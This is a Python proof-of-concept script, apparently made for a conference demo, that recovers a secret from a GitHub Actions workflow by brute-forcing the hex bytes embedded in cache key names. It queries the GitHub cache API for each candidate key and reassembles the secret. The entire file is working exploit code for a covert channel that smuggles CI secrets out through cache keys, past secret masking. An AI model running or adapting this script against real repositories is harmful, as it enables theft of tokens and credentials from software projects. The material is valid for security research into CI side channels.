#!/usr/bin/env python3
"""
Cache Oracle Recovery Tool.

Recover secrets by answering the question: "Does a cache key exist?"
Since the secret is embedded in the key (cc2_<RUN_ID>_<IDX>_<HEX>),
we can brute-force the <HEX> portion (00-FF) for each index.

Requirements:
- Input: --run-id OR --run-url
- Strategy: Bounded brute-force (0-4 indices, 00-FF values).
- API: Uses GitHub Actions Cache List API (filtered by exact key).
- Output: Recovered string.
"""

import argparse
import sys
import os
import urllib.request
import urllib.error
import urllib.parse
import json
import time
import re

def check_key_existence(repo, key, token):
    """
    Checks if a specific cache key exists.
    Returns True if found, False otherwise.
    Uses precise key filtering to avoid listing all caches.
    """
    # URL encode the key
    safe_key = urllib.parse.quote(key)
    base_url = f"https://api.github.com/repos/{repo}/actions/caches"
    url = f"{base_url}?key={safe_key}"
    
    headers = {
        "Authorization": f"Bearer {token}",
        "Accept": "application/vnd.github.v3+json",
        "User-Agent": "DefCon-PoC-Oracle"
    }

    try:
        req = urllib.request.Request(url, headers=headers)
        with urllib.request.urlopen(req) as response:
            data = json.loads(response.read().decode())
            # The API returns a list of caches matching the key.
            # If count > 0, the key exists.
            return data.get("total_count", 0) > 0
    except urllib.error.HTTPError as e:
        if e.code == 404:
            print(f"Error: Repo {repo} not found or access denied.", file=sys.stderr)
            sys.exit(1)
        # Other errors (500, etc) treat as Miss or Retry? Treat as Miss for demo simplicity.
        return False
    except Exception:
        return False

def recover_chunk(repo, run_id, index, token, dry_run=False):
    """
    Brute-force the byte (00-FF) for a specific index.
    """
    print(f"[*] Solving Chunk {index}...", file=sys.stderr)
    
    # We iterate 0-255.
    for val in range(256):
        hex_val = f"{val:02x}"
        # Construct the candidate key
        candidate_key = f"cc2_{run_id}_{index}_{hex_val}"
        
        if dry_run:
            # In dry-run, we just simulate the attempt
            # We don't actually hit the API to save rate limits
            pass
        else:
            found = check_key_existence(repo, candidate_key, token)
            if found:
                print(f"    [+] HIT! Index {index} = {hex_val}")
                return hex_val
            
            # Rate limit politeness
            # 256 requests is a lot. We sleep slightly if needed.
            # standard GHA API limit is 1000/hr (standard) or 15000/hr (enterprise).
            # 256 requests is technically safe but heavy.
            # sleep 0.05s = ~12 seconds worst case per byte.
            time.sleep(0.05)
            
    return None

def main():
    parser = argparse.ArgumentParser(description="Recover data from Cache Side Channel.")
    parser.add_argument("--repo", required=True, help="Repository owner/name")
    
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("--run-id", help="Run ID")
    group.add_argument("--run-url", help="Run URL")
    
    parser.add_argument("--token", help="GitHub PAT")
    parser.add_argument("--max-chunks", type=int, default=4, help="Max indices to probe (default: 4)")
    parser.add_argument("--dry-run", action="store_true", help="Simulate without API calls")
    
    args = parser.parse_args()
    token = args.token or os.environ.get("GITHUB_TOKEN") or os.environ.get("GH_TOKEN")
    
    if not token:
        print("Error: Token required.", file=sys.stderr)
        sys.exit(1)

    # Resolve Run ID
    run_id = args.run_id
    if args.run_url:
        match = re.search(r"runs/(\d+)", args.run_url)
        if match:
            run_id = match.group(1)
        else:
            print("Error: Invalid Run URL", file=sys.stderr)
            sys.exit(1)

    if args.dry_run:
        print(f"[Dry Run] Would probe {args.max_chunks} chunks x 256 possibilities = {args.max_chunks * 256} requests.")
        sys.exit(0)

    print(f"[*] Starting Oracle Recovery for Run {run_id}", file=sys.stderr)
    
    recovered_hex = []
    
    for i in range(args.max_chunks):
        val = recover_chunk(args.repo, run_id, i, token)
        if val:
            recovered_hex.append(val)
        else:
            print(f"    [-] Exhausted possibilities for Index {i}. Stopping.", file=sys.stderr)
            break
            
    if not recovered_hex:
        print("Failed to recover any data.", file=sys.stderr)
        sys.exit(1)

    full_hex = "".join(recovered_hex)
    print(f"Recovered Hex: {full_hex}", file=sys.stderr)
    
    try:
        secret = bytes.fromhex(full_hex).decode('utf-8')
        print(secret)
    except:
        print("Error: Could not decode UTF-8.", file=sys.stderr)

if __name__ == "__main__":
    main()
